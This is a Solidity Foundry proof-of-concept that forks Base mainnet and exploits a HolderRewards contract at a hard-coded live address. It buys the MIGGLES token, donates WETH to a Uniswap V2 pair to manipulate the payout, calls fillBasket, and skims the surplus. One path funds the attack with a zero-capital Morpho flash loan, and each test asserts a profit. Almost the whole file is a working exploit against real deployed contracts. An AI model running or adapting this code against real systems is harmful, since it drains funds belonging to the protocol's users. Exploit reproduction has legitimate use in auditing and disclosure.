// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function deal(address, uint256) external;
    function envOr(string calldata, string calldata) external view returns (string memory);
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
interface IWETH is IERC20 { function deposit() external payable; function withdraw(uint256) external; }
interface IUniV2Pair {
    function token0() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
    function skim(address) external;
}
struct PoolKey { address currency0; address currency1; uint24 fee; int24 tickSpacing; address hooks; }
struct Hop { uint8 venue; PoolKey key; address pool; address factory; bool inIsToken0; }
interface IHolderRewards {
    function fillBasket(uint256 slot, uint256 pairOut, Hop[] calldata a, Hop[] calldata b, address c, address d) external;
    function fillableFor(uint256 slot) external view returns (uint256);
}
interface IMorpho {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

contract BaseFreshPoC {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant REWARDS = 0xE7aF87fcc2bd6f6a41eA2Db7E66778C10e6287aA;
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address constant MIGGLES = 0xB1a03EdA10342529bBF8EB700a06C60441fEf25d;
    address constant PAIR = 0x17A3Ad8c74c4947005aFEDa9965305ae2EB2518a;
    address constant MORPHO = 0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb;
    uint256 constant PIN = 77058887;
    event log_named_uint(string key, uint256 val);
    receive() external payable {}

    function setUp() public {
        vm.createSelectFork(vm.envOr("BASE_RPC", string("https://base.drpc.org")), PIN);
        vm.deal(address(this), 5000 ether);
    }

    function _run(uint256 donation) internal {
        uint256 wrap = donation + 100 ether;
        IWETH(WETH).deposit{value: wrap}();
        uint256 wethStart = IERC20(WETH).balanceOf(address(this));
        (uint112 r0, uint112 r1,) = IUniV2Pair(PAIR).getReserves();
        uint256 migOut = 30e18;
        uint256 amountIn = (uint256(r0) * migOut * 1000) / ((uint256(r1) - migOut) * 997) + 1;
        IERC20(WETH).transfer(PAIR, amountIn);
        IUniV2Pair(PAIR).swap(0, migOut, address(this), "");
        IERC20(MIGGLES).approve(REWARDS, type(uint256).max);
        IERC20(WETH).transfer(PAIR, donation);
        uint256 fillable = IHolderRewards(REWARDS).fillableFor(0);
        uint256 wethBefore = IERC20(WETH).balanceOf(address(this));
        uint256 migBefore = IERC20(MIGGLES).balanceOf(address(this));
        Hop[] memory empty = new Hop[](0);
        IHolderRewards(REWARDS).fillBasket(0, fillable, empty, empty, address(0), address(0));
        uint256 payout = IERC20(WETH).balanceOf(address(this)) - wethBefore;
        uint256 migRequired = migBefore - IERC20(MIGGLES).balanceOf(address(this));
        IUniV2Pair(PAIR).skim(address(this));
        uint256 wethProfit = IERC20(WETH).balanceOf(address(this)) - wethStart;
        emit log_named_uint("r0", r0); emit log_named_uint("r1", r1);
        emit log_named_uint("mig_out", migOut);
        emit log_named_uint("amountIn_weth", amountIn);
        emit log_named_uint("payout_weth", payout);
        emit log_named_uint("mig_required", migRequired);
        emit log_named_uint("mig_left", IERC20(MIGGLES).balanceOf(address(this)));
        emit log_named_uint("weth_profit", wethProfit);
        require(wethProfit > 0, "no profit");
    }

    function test_deterministic_2000eth() external { _run(2000 ether); }

    // Atomic zero-capital flashloan via Morpho Blue (or with tiny WETH for MIGGLES buy)
    function onMorphoFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender == MORPHO, "caller");
        // assets = WETH borrowed. Buy 30 MIGGLES out of borrowed WETH, donate rest, fill, skim, repay.
        uint256 migOut = 30e18;
        (uint112 r0, uint112 r1,) = IUniV2Pair(PAIR).getReserves();
        uint256 amountIn = (uint256(r0) * migOut * 1000) / ((uint256(r1) - migOut) * 997) + 1;
        IERC20(WETH).transfer(PAIR, amountIn);
        IUniV2Pair(PAIR).swap(0, migOut, address(this), "");
        IERC20(MIGGLES).approve(REWARDS, type(uint256).max);
        uint256 donation = assets - amountIn;
        IERC20(WETH).transfer(PAIR, donation);
        uint256 fillable = IHolderRewards(REWARDS).fillableFor(0);
        uint256 wethBefore = IERC20(WETH).balanceOf(address(this));
        Hop[] memory empty = new Hop[](0);
        IHolderRewards(REWARDS).fillBasket(0, fillable, empty, empty, address(0), address(0));
        uint256 payout = IERC20(WETH).balanceOf(address(this)) - wethBefore;
        IUniV2Pair(PAIR).skim(address(this));
        uint256 bal = IERC20(WETH).balanceOf(address(this));
        emit log_named_uint("fl_assets", assets);
        emit log_named_uint("fl_amountIn", amountIn);
        emit log_named_uint("fl_payout", payout);
        emit log_named_uint("fl_balance_after_skim", bal);
        // approve repayment (fee will be whatever Morpho pulls; must be >= assets+fee)
        IERC20(WETH).approve(MORPHO, type(uint256).max);
        emit log_named_uint("fl_mig_left", IERC20(MIGGLES).balanceOf(address(this)));
    }

    function test_morpho_flashloan() external {
        uint256 ethStart = address(this).balance;
        // no initial WETH; morpho flashloan 2000 WETH; fee if any must be paid from leftover; callbacks handles
        uint256 wethStart = IERC20(WETH).balanceOf(address(this));
        IMorpho(MORPHO).flashLoan(WETH, 2000 ether, "");
        uint256 wethEnd = IERC20(WETH).balanceOf(address(this));
        emit log_named_uint("fl_weth_start", wethStart);
        emit log_named_uint("fl_weth_end", wethEnd);
        emit log_named_uint("fl_weth_gain", wethEnd - wethStart);
        require(wethEnd > wethStart, "flashloan no profit");
    }

    function test_negative_no_donation_is_loss() external {
        uint256 wrap = 100 ether;
        IWETH(WETH).deposit{value: wrap}();
        uint256 wethStart = IERC20(WETH).balanceOf(address(this));
        (uint112 r0, uint112 r1,) = IUniV2Pair(PAIR).getReserves();
        uint256 migOut = 300e18;
        uint256 amountIn = (uint256(r0) * migOut * 1000) / ((uint256(r1) - migOut) * 997) + 1;
        IERC20(WETH).transfer(PAIR, amountIn);
        IUniV2Pair(PAIR).swap(0, migOut, address(this), "");
        IERC20(MIGGLES).approve(REWARDS, type(uint256).max);
        uint256 fillable = IHolderRewards(REWARDS).fillableFor(0);
        uint256 migBefore = IERC20(MIGGLES).balanceOf(address(this));
        Hop[] memory empty = new Hop[](0);
        IHolderRewards(REWARDS).fillBasket(0, fillable, empty, empty, address(0), address(0));
        uint256 migRequired = migBefore - IERC20(MIGGLES).balanceOf(address(this));
        uint256 wethEnd = IERC20(WETH).balanceOf(address(this));
        emit log_named_uint("neg_amountIn", amountIn);
        emit log_named_uint("neg_migOut", migOut);
        emit log_named_uint("neg_migRequired", migRequired);
        emit log_named_uint("neg_wethEnd", wethEnd);
        emit log_named_uint("neg_wethStart", wethStart);
        require(wethEnd < wethStart, "expected loss without donation");
    }
}
